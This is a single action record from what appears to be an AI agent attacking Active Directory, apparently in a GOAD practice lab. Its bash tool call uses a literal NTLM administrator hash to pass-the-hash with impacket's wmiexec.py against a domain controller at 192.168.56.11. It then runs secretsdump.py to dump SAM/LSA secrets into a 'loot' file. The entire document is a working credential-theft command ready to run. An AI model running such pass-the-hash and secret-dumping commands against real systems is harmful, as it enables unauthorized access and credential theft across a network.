# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"在 DC02 用本地管理员哈希确认身份并转储 SAM/LSA","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 H=aad3b435b51404eeaad3b435b51404ee:dbd13e1c4e338284ac4e9874f7de6ef4; echo '=== whoami on DC02 ==='; timeout 60 python3 ~/.local/bin/wmiexec.py -hashes $H Administrator@192.168.56.11 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -4; echo '=== secretsdump SAM/LSA on DC02 ==='; timeout 240 python3 ~/.local/bin/secretsdump.py -hashes $H Administrator@192.168.56.11 -outputfile /tmp/goad/loot/dc02_local.txt 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | head -40","timeout":330},"identifier":"dc02_whoami_secretsdump"}
```

